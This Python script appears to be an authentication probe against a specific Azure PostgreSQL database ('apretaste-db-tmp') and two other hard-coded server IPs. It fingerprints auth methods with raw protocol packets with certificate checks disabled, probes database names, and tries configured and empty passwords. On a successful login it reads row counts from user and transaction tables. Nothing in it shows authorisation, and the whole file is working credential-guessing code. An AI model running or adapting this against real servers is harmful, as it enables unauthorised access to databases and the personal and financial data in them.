#!/usr/bin/env python3
"""R112 pre-window auth probe against apretaste-db-tmp PG (Azure runner).
 - egress/DNS/TCP/non-SSL checks
 - raw TLS startup packet: auth method (SCRAM/MD5/cleartext) per user + Entra-format check
 - db name pg_hba probe
 - small bounded password tests (<=5 per user; empty pw separately)
Never prints plaintext passwords; result.json holds hit info only (password b64) on HIT.
Usage: python3 pg_authprobe.py outdir   (expects outdir/cfg.json from secret)"""
import os, sys, json, time, hashlib, base64, socket, ssl, struct, subprocess

HOST='apretaste-db-tmp.postgres.database.azure.com'
IP='20.62.105.107'
PORT=5432
DB='apretaste'
WINDIR=sys.argv[1] if len(sys.argv)>1 else 'out'
AUTH_NAMES={0:'OK',3:'CleartextPassword',5:'MD5',10:'SASL',11:'SASLContinue',12:'SASLFinal'}

def log(*a): print(*a, flush=True)
def h6(p): return hashlib.md5(p.encode()).hexdigest()[:6]

def recv_exact(s, n):
    b=b''
    while len(b)<n:
        c=s.recv(n-len(b))
        if not c: raise EOFError('eof')
        b+=c
    return b

def read_msg(s):
    hdr=recv_exact(s,5)
    typ=chr(hdr[0]); ln=struct.unpack('!I',hdr[1:5])[0]
    body=recv_exact(s, ln-4) if ln>4 else b''
    return typ, body

def parse_err(body):
    out={}; i=0
    while i<len(body) and body[i]!=0:
        t=chr(body[i]); i+=1
        j=body.find(b'\x00', i)
        if j<0: break
        out[t]=body[i:j].decode('utf-8','replace'); i=j+1
    return {'S':out.get('S',''),'C':out.get('C',''),'M':out.get('M','')}

def startup_packet(user, db):
    params=b'user\x00'+user.encode()+b'\x00database\x00'+db.encode()+b'\x00\x00'
    return struct.pack('!II', len(params)+8, 196608)+params

def auth_probe(user, db=DB, use_ssl=True, timeout=8):
    res={'user':user,'db':db,'ssl':use_ssl}
    t0=time.time()
    s=socket.create_connection((IP,PORT), timeout=timeout)
    try:
        if use_ssl:
            s.sendall(struct.pack('!II',8,80877103))
            r=s.recv(1)
            res['ssl_reply']=r.decode('latin1')
            if r==b'S':
                ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
                s=ctx.wrap_socket(s, server_hostname=HOST)
                res['tls']=s.version()
        s.sendall(startup_packet(user, db))
        typ, body = read_msg(s)
        res['msg_type']=typ
        if typ=='R':
            code=struct.unpack('!I', body[:4])[0]
            res['auth_code']=code; res['auth_name']=AUTH_NAMES.get(code,str(code))
            if code==10:
                res['mechanisms']=[m.decode() for m in body[4:].split(b'\x00') if m]
            elif code==5:
                res['salt']=body[4:8].hex()
        elif typ=='E':
            res['error']=parse_err(body)
        res['dt']=round(time.time()-t0,2)
    except Exception as e:
        res['exc']=repr(e)[:160]
    finally:
        try: s.close()
        except Exception: pass
    return res

def try_login(user, pw, timeout=6):
    import psycopg2
    t0=time.time()
    try:
        conn=psycopg2.connect(host=HOST, port=PORT, user=user, password=pw, dbname=DB,
                              sslmode='require', connect_timeout=timeout, application_name='psql')
        cur=conn.cursor()
        cur.execute("select current_user, current_database(), coalesce(inet_server_addr()::text,''), version()")
        info=cur.fetchone(); conn.close()
        return {'status':'HIT','info':[str(x) for x in info],'dt':round(time.time()-t0,2)}
    except Exception as e:
        msg=str(e); low=msg.lower()
        last=msg.strip().splitlines()[-1][:160] if msg.strip() else ''
        if 'password authentication failed' in low or 'does not exist' in low:
            return {'status':'MISS','msg':last,'dt':round(time.time()-t0,2)}
        return {'status':'ERR','msg':msg.strip().replace('\n',' ')[:200],'dt':round(time.time()-t0,2)}

def md5_auth(user, pw, db=DB, timeout=8):
    """Raw MD5 handshake (works for empty password too). Returns HIT/MISS/ERR."""
    try:
        s=socket.create_connection((IP,PORT), timeout=timeout)
        s.sendall(struct.pack('!II',8,80877103)); r=s.recv(1)
        if r!=b'S': return {'status':'ERR','msg':'ssl_reply=%r'%r}
        ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
        s=ctx.wrap_socket(s, server_hostname=HOST)
        s.sendall(startup_packet(user, db))
        typ, body = read_msg(s)
        if typ!='R': return {'status':'ERR','msg':'unexpected msg %s'%typ}
        code=struct.unpack('!I', body[:4])[0]
        if code!=5: return {'status':'ERR','msg':'auth code %d'%code}
        salt=body[4:8]
        inner=hashlib.md5((pw+user).encode()).hexdigest().encode()
        resp='md5'+hashlib.md5(inner+salt).hexdigest()
        payload=resp.encode()+b'\x00'
        s.sendall(b'p'+struct.pack('!I', len(payload)+4)+payload)
        while True:
            typ, body = read_msg(s)
            if typ=='R':
                c=struct.unpack('!I', body[:4])[0]
                if c==0:
                    try: s.close()
                    except Exception: pass
                    return {'status':'HIT'}
            elif typ=='E':
                try: s.close()
                except Exception: pass
                return {'status':'MISS','msg':parse_err(body).get('M','')[:140]}
            elif typ=='Z':
                try: s.close()
                except Exception: pass
                return {'status':'HIT'}
    except Exception as e:
        return {'status':'ERR','msg':repr(e)[:160]}

def sh(cmd, t=10):
    try:
        r=subprocess.run(['bash','-c',cmd], capture_output=True, timeout=t)
        return (r.stdout+r.stderr).decode('utf-8','replace').strip()[:400]
    except Exception as e:
        return 'EXC '+repr(e)[:120]

def main():
    os.makedirs(WINDIR, exist_ok=True)
    cfg=json.load(open(os.path.join(WINDIR,'cfg.json')))
    lines=[]
    def P(x): log(x); lines.append(x)
    out={'ts':time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())}
    # 1) egress / dns / tcp
    out['ipify']=sh('curl -s4 -m 10 https://api.ipify.org')
    out['dns']=sh("getent ahostsv4 %s | awk '{print $1}' | sort -u | tr '\\n' ' '" % HOST)
    t0=time.time()
    rc=sh('timeout 8 bash -c "cat < /dev/null > /dev/tcp/%s/%d"; echo rc=$?' % (IP,PORT))
    out['tcp_tmp']=rc+' dt=%.2f' % (time.time()-t0)
    out['tcp_old_prod']=sh('timeout 4 bash -c "cat < /dev/null > /dev/tcp/137.116.53.68/5432"; echo rc=$?')
    out['tcp_old_stage']=sh('timeout 4 bash -c "cat < /dev/null > /dev/tcp/52.150.18.146/5432"; echo rc=$?')
    P('EGRESS ip=%s dns=[%s] tcp_tmp=%s old_prod=%s old_stage=%s' % (out['ipify'], out['dns'], out['tcp_tmp'], out['tcp_old_prod'], out['tcp_old_stage']))
    # 2) raw auth probes
    probes=[]
    for u in ['apretaste','zzprobe','probe@apretaste.org','probe@apretaste.onmicrosoft.com']:
        r=auth_probe(u); probes.append(r)
        P('AUTH user=%s msg=%s code=%s name=%s mechs=%s err=%s tls=%s dt=%s' % (
            u, r.get('msg_type'), r.get('auth_code'), r.get('auth_name'), r.get('mechanisms'),
            (r.get('error') or {}).get('M',''), r.get('tls',''), r.get('dt')))
        time.sleep(0.3)
    r=auth_probe('apretaste', use_ssl=False); probes.append(r)
    P('AUTH_NOSSL user=apretaste msg=%s err=%s' % (r.get('msg_type'), (r.get('error') or {}).get('M','')[:160]))
    out['auth_probes']=probes
    # 3) db-name pg_hba probe (wrong pw)
    dbp=[]
    for db in ['apretaste','postgres','core4','template1']:
        r=try_login('apretaste','qd7Zm2xK9pL4vX8n') if db==DB else None
        if db!=DB:
            # raw probe with different db name
            r=auth_probe('apretaste', db=db)
            P('DBPROBE db=%s msg=%s code=%s err=%s' % (db, r.get('msg_type'), r.get('auth_name'), (r.get('error') or {}).get('M','')[:140]))
            dbp.append({'db':db,'msg':r.get('msg_type'),'err':(r.get('error') or {}).get('M','')[:140]})
        else:
            dbp.append({'db':db,'msg':'psql','err':(r or {}).get('msg','')[:140]})
        time.sleep(0.2)
    out['db_probe']=dbp
    # 4) bounded password tests
    results=[]; hit=None
    nconn=0
    def run_user(user, pws, label):
        nonlocal hit, nconn
        for i,pw in enumerate(pws):
            if hit: return
            r=try_login(user, pw); nconn+=1
            rec={'user':user,'label':label,'idx':i,'pwmd5_6':h6(pw),'pwlen':len(pw),'status':r['status']}
            if r['status']=='HIT':
                rec['info']=r.get('info'); hit={'user':user,'pw':pw,'info':r.get('info'),'label':label}
            elif r['status']=='ERR': rec['msg']=r.get('msg')
            if r['status']!='MISS': rec['msg']=r.get('msg','')
            results.append(rec)
            P('TRY user=%s label=%s idx=%d md5_6=%s len=%d status=%s %s' % (user,label,i,h6(pw),len(pw),r['status'],(r.get('msg') or '')[:120]))
            time.sleep(0.25)
    for t in cfg.get('tests',[]):
        run_user(t['user'], t.get('pws',[]), 'pw')
    for u in cfg.get('empty_users',[]):
        run_user(u, [''], 'empty')
    # 4b) raw MD5 handshake: empty password + control
    md5res=[]
    ctl=md5_auth('apretaste','qd7Zm2xK9pL4vX8n'); md5res.append({'user':'apretaste','kind':'control_wrong','status':ctl['status'],'msg':ctl.get('msg','')})
    P('MD5 control user=apretaste status=%s msg=%s' % (ctl['status'], ctl.get('msg','')[:120]))
    for u in cfg.get('md5_empty_users',[]):
        r=md5_auth(u,''); nconn+=1
        md5res.append({'user':u,'kind':'empty','status':r['status'],'msg':r.get('msg','')})
        P('MD5_EMPTY user=%s status=%s msg=%s' % (u, r['status'], r.get('msg','')[:120]))
        if r['status']=='HIT' and not hit: hit={'user':u,'pw':'','info':None,'label':'md5_empty'}
        time.sleep(0.3)
    out['md5_probes']=md5res
    out['results']=results
    out['nconn']=nconn
    # 5) on hit: minimal read
    if hit:
        try:
            import psycopg2
            conn=psycopg2.connect(host=HOST, port=PORT, user=hit['user'], password=hit['pw'], dbname=DB,
                                  sslmode='require', connect_timeout=8, application_name='psql')
            conn.autocommit=True; cur=conn.cursor()
            qs=[('conn',"select current_user||'|'||current_database()||'|'||coalesce(inet_server_addr()::text,'')||'|'||version()"),
                ('counts',"select (select count(*) from transactions_balance) tb, (select count(*) from person) person, (select count(*) from news_articles) news")]
            txt=[]
            for n,q in qs:
                try:
                    cur.execute(q); rows=cur.fetchall()
                    txt.append('### %s\n'%n+'\n'.join(';'.join(str(v) for v in row) for row in rows))
                except Exception as e: txt.append('### %s ERR %s'%(n,e))
            conn.close()
            open(os.path.join(WINDIR,'hit_read.txt'),'w').write('\n'.join(txt)+'\n')
            P('HIT_READ '+txt[0][:200].replace('\n',' | '))
        except Exception as e:
            P('HIT_READ ERR '+repr(e)[:160])
    out['hit']={'user':hit['user'],'pwmd5_6':h6(hit['pw']),'pw_b64':base64.b64encode(hit['pw'].encode()).decode(),'label':hit['label'],'info':hit.get('info')} if hit else None
    out['total_conn']=nconn
    open(os.path.join(WINDIR,'result.json'),'w').write(json.dumps(out,ensure_ascii=False,indent=1))
    open(os.path.join(WINDIR,'probe.txt'),'w').write('\n'.join(lines)+'\n')
    P('DONE hit=%s nconn=%d' % (bool(hit), nconn))

if __name__=='__main__':
    main()
